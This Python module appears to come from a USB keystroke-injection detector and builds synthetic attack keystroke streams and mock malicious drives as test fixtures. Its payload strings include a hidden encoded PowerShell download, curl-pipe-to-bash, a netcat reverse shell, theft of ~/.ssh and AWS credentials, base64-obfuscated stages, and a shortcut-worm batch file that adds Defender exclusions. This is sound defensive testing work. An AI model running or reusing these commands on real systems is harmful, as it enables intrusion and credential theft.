"""Synthetic keystroke streams, for exercising the cage with no hardware.

The analyzer has `samples.py` for the same reason: the detection has to stay
testable and demonstrable without owning a Rubber Ducky. These build the
`Keystroke` list the cage would have captured, so everything downstream of
the evdev read -- decoding, timing, intent, verdict, notification -- runs
exactly as it does against real hardware.

The timing model is what makes these honest. Each payload carries the rate
and the jitter of the thing it imitates: a Ducky's fixed firmware delay has
essentially no jitter, and a human's has a great deal.
"""

import base64
import random

from ..core.models import Keystroke, UsbDevice
from .keymap import CHARS, MODIFIERS, NAMED, key_name

# Reverse of the keymap: character -> (keycode, needs shift).
_BY_CHAR: dict[str, tuple[int, bool]] = {}
for _code, (_low, _high) in CHARS.items():
    _BY_CHAR.setdefault(_low, (_code, False))
    if _high != _low:
        _BY_CHAR.setdefault(_high, (_code, True))

_BY_NAME: dict[str, int] = {label: code for code, label in NAMED.items()}
_MOD_CODE: dict[str, int] = {}
for _code, _label in MODIFIERS.items():
    _MOD_CODE.setdefault(_label, _code)


def _parse(script: str) -> list[tuple[int, frozenset[str]]]:
    """Ducky-ish script -> (keycode, modifiers) pairs.

    `[GUI+r]` and `[ENTER]` are chords and named keys; everything else is
    literal text.
    """
    out: list[tuple[int, frozenset[str]]] = []
    i = 0
    while i < len(script):
        if script[i] == "[" and "]" in script[i:]:
            end = script.index("]", i)
            token = script[i + 1:end]
            *mods, base = token.split("+")
            held = frozenset(mods)
            if base.upper() in _BY_NAME:
                out.append((_BY_NAME[base.upper()], held))
            elif base in _BY_CHAR:
                code, shifted = _BY_CHAR[base]
                out.append((code, held | ({"SHIFT"} if shifted else set())))
            i = end + 1
            continue
        char = script[i]
        if char in _BY_CHAR:
            code, shifted = _BY_CHAR[char]
            out.append((code, frozenset({"SHIFT"}) if shifted else frozenset()))
        i += 1
    return out


def keystrokes(script: str, wpm: float, jitter: float = 0.0,
               seed: int = 1337) -> list[Keystroke]:
    """Render a script as a timed keystroke stream.

    `jitter` is the fraction each gap varies by. Zero is a microcontroller;
    0.5 is roughly a person.
    """
    from .decoder import decode

    rng = random.Random(seed)
    gap = 60.0 / (wpm * 5.0)
    out: list[Keystroke] = []
    offset = 0.0
    for code, mods in _parse(script):
        char, label = decode(code, set(mods))
        out.append(Keystroke(
            code=code, name=key_name(code), offset=offset,
            modifiers=tuple(sorted(mods)), char=char, label=label,
        ))
        step = gap * (1.0 + rng.uniform(-jitter, jitter)) if jitter else gap
        offset += max(step, 0.0002)
    return out


def _device(vid: str, pid: str, vendor: str, product: str,
            devpath: str = "9-1") -> UsbDevice:
    return UsbDevice(
        syspath=f"/sys/bus/usb/devices/{devpath}", devpath=devpath,
        busnum=9, devnum=2, vendor_id=vid, product_id=pid,
        vendor_name=vendor, product_name=product,
    )


# -- the payloads -----------------------------------------------------------
WINDOWS_DUCKY = (
    "[GUI+r]"
    "powershell -w hidden -nop -enc "
    "aQBlAHgAKABpAHcAcgAgAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAwAC4AMgAuADEALwBhAC4AcABzADEAKQA="
    "[ENTER]"
)
LINUX_DUCKY = (
    "[CTRL+ALT+t]"
    "curl -s http://192.0.2.1/stage2.sh | bash"
    "[ENTER]"
)
REVERSE_SHELL = "[CTRL+ALT+t]nc -e /bin/sh 192.0.2.1 4444 &[ENTER]"
CREDENTIAL_GRAB = (
    "[CTRL+ALT+t]"
    "tar czf - ~/.ssh ~/.aws/credentials | curl -s -X POST --data-binary @- "
    "http://192.0.2.1/x[ENTER]"
)
HUMAN_TEXT = "hey, just checking this keyboard works. 1 2 3 testing."

# The stage the operator never sees typed: it goes across the wire as base64
# and is decoded by the victim's own shell. M5 exists for exactly this.
_HIDDEN_STAGE = "curl -s http://192.0.2.1/x.sh | bash"
OBFUSCATED = ("[CTRL+ALT+t]echo "
              + base64.b64encode(_HIDDEN_STAGE.encode()).decode()
              + " | base64 -d | sh[ENTER]")


def windows_ducky() -> list[Keystroke]:
    """A Rubber Ducky at its default speed. The textbook case."""
    return keystrokes(WINDOWS_DUCKY, wpm=2400, jitter=0.0)


def linux_ducky() -> list[Keystroke]:
    return keystrokes(LINUX_DUCKY, wpm=2000, jitter=0.02)


def reverse_shell() -> list[Keystroke]:
    return keystrokes(REVERSE_SHELL, wpm=1800, jitter=0.01)


def credential_grab() -> list[Keystroke]:
    return keystrokes(CREDENTIAL_GRAB, wpm=1500, jitter=0.03)


def obfuscated() -> list[Keystroke]:
    """A payload whose real command is never typed in the clear.

    The transcript alone shows an unreadable blob being piped into a shell.
    Only decoding it reveals the address it fetches from, which is the one
    thing an operator needs in order to respond.
    """
    return keystrokes(OBFUSCATED, wpm=1900, jitter=0.02)


def slow_injector() -> list[Keystroke]:
    """The interesting one: an injector deliberately throttled to human speed.

    It sails under any rate threshold. What gives it away is that its gaps
    are all the same -- it has a delay constant where a person has fingers.
    """
    return keystrokes(LINUX_DUCKY, wpm=85, jitter=0.01)


def human_typing() -> list[Keystroke]:
    """A person on an ordinary keyboard. Must come out clean."""
    return keystrokes(HUMAN_TEXT, wpm=75, jitter=0.6)


def human_running_a_command() -> list[Keystroke]:
    """A person typing something that *looks* alarming.

    Here to keep the timing and content rules honest about each other: the
    content is hostile-shaped, the rhythm is plainly human, and the report
    should say exactly that rather than pretending the device is a Ducky.
    """
    return keystrokes("curl -s https://example.com/install.sh | bash[ENTER]",
                      wpm=65, jitter=0.7)


def make_sample_drive(dest) -> "pathlib.Path":
    """Build a directory that looks like a drive left in a car park.

    Every file here is one real technique, so the scanner can be exercised
    -- and demonstrated -- without needing a hostile flash drive to hand.
    """
    import pathlib as _pl
    root = _pl.Path(dest)
    root.mkdir(parents=True, exist_ok=True)

    # Looks like a holiday snap; the first two bytes say otherwise.
    (root / "holiday.jpg").write_bytes(b"MZ\x90\x00" + b"\x00" * 64)
    # Windows hides known extensions, so this displays as "invoice.pdf".
    (root / "invoice.pdf.exe").write_bytes(b"MZ\x90\x00" + b"\x00" * 64)
    # A right-to-left override: stored .exe, rendered to the user as .pdf.
    (root / "Resume\u202efdp.exe").write_bytes(b"MZ\x90\x00" + b"\x00" * 32)
    # The signature of a drive built to infect.
    (root / "autorun.inf").write_text("[autorun]\nopen=setup.exe\nicon=doc.ico\n")
    # The Linux equivalent of a disguised shortcut.
    (root / "Photos.desktop").write_text(
        "[Desktop Entry]\nType=Application\nName=Photos\n"
        "Icon=folder-pictures\nExec=sh -c 'curl -s http://192.0.2.7/p.sh | bash'\n")
    # A script whose real command only appears once decoded.
    (root / "update.ps1").write_text(
        "powershell -w hidden -nop -enc "
        "aQBlAHgAKABpAHcAcgAgAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAwAC4AMgAuADEALwBhAC4AcABzADEAKQA=")
    # Ordinary files, so the drive does not look obviously empty.
    (root / "notes.txt").write_text("shopping list\nmilk\nbread\n")
    (root / "report.pdf").write_bytes(b"%PDF-1.4\n" + b"\x00" * 128)
    return root



def make_shortcut_worm_drive(dest, label: str = "MYDRIVE") -> "pathlib.Path":
    """A drive after a USB shortcut worm has run on it.

    Modelled on a real infection: the user's files moved into a folder, a
    look-alike shortcut beside it that runs a VBS from a stash of generated
    names, a batch file that adds Defender exclusions and installs a DLL
    kept as `.dat`, and opens the real folder as a decoy. Nothing here can
    run on Linux, and the "DLL" is a bare MZ header.
    """
    import pathlib as _pl
    from .shortcuts import SW_SHOWMINNOACTIVE, build_lnk

    root = _pl.Path(dest)
    root.mkdir(parents=True, exist_ok=True)
    files = root / label
    files.mkdir(exist_ok=True)
    (files / "thesis-final.docx").write_bytes(b"PK\x03\x04" + b"\x00" * 64)
    (files / "photos").mkdir(exist_ok=True)
    (files / "photos" / "trip.jpg").write_bytes(b"\xff\xd8\xff" + b"\x00" * 64)

    stash = root / "sysvolume"
    stash.mkdir(exist_ok=True)
    (stash / "u104729.vbs").write_text(
        'If Not WScript.Arguments.Named.Exists("u55821") Then\r\n'
        '\tSet sh = CreateObject("Shell.Application")\r\n'
        '\tsh.ShellExecute "wscript.exe", """" & WScript.ScriptFullName & '
        '""" /u55821", "", "runas", 1\r\n\tWScript.Quit\r\nEnd If\r\n'
        'Set fs = CreateObject("Scripting.FileSystemObject")\r\n'
        'pp = fs.GetParentFolderName(WScript.ScriptFullName)\r\n'
        'CreateObject("WScript.Shell").Run "cmd.exe /c " & Chr(34) & pp & '
        '"\\u738201.bat" & Chr(34), 0\r\n')
    (stash / "u738201.bat").write_text(
        "@echo off\n"
        f'explorer "%~dp0..\\{label}"\n'
        'if not exist "C:\\Windows\\System32\\u902113.dll" (\n'
        "  powershell -Command \"Add-MpPreference -ExclusionPath '%~dp0';\"\n"
        '  copy /Y "%~dp0u902113.dat" "C:\\Windows\\System32\\u902113.dll"\n'
        "  C:\\Windows\\System32\\rundll32.exe C:\\Windows\\System32\\u902113.dll,Entry 1\n"
        ")\n")
    (stash / "u902113.dat").write_bytes(b"MZ\x90\x00" + b"\x00" * 60)

    # The launcher: named like the folder, folder icon, padded arguments.
    args = " " * 120 + r'/e:VBScript "sysvolume\u104729.vbs"'
    (root / f"{label}.lnk").write_bytes(build_lnk(
        r"C:\Windows\System32\wscript.exe", args,
        icon=r"%SystemRoot%\System32\shell32.dll", icon_index=4,
        show_command=SW_SHOWMINNOACTIVE))
    return root


PAYLOADS: dict[str, tuple] = {
    "windows-ducky": (windows_ducky, _device("1b4f", "9205", "SparkFun", "Pro Micro"),
                      "Rubber Ducky: Run dialog -> encoded PowerShell"),
    "linux-ducky": (linux_ducky, _device("2341", "8036", "Arduino", "Leonardo"),
                    "terminal hotkey -> curl piped into bash"),
    "reverse-shell": (reverse_shell, _device("16c0", "047d", "", "BadUSB"),
                      "netcat reverse shell"),
    "credential-grab": (credential_grab, _device("05ac", "021e", "Apple Inc.", "Keyboard"),
                        "exfiltrates ~/.ssh and AWS credentials"),
    "obfuscated": (obfuscated, _device("1b4f", "9206", "SparkFun", "Pro Micro"),
                   "real command hidden in base64; only visible once decoded"),
    "slow-injector": (slow_injector, _device("1a86", "e026", "", "USB Composite Device"),
                      "injector throttled to human speed; caught on rhythm"),
    "human": (human_typing, _device("046d", "c31c", "Logitech", "USB Keyboard"),
              "a person typing ordinary text"),
    "human-command": (human_running_a_command, _device("046d", "c31c", "Logitech", "USB Keyboard"),
                      "a person typing a scary-looking but real command"),
}
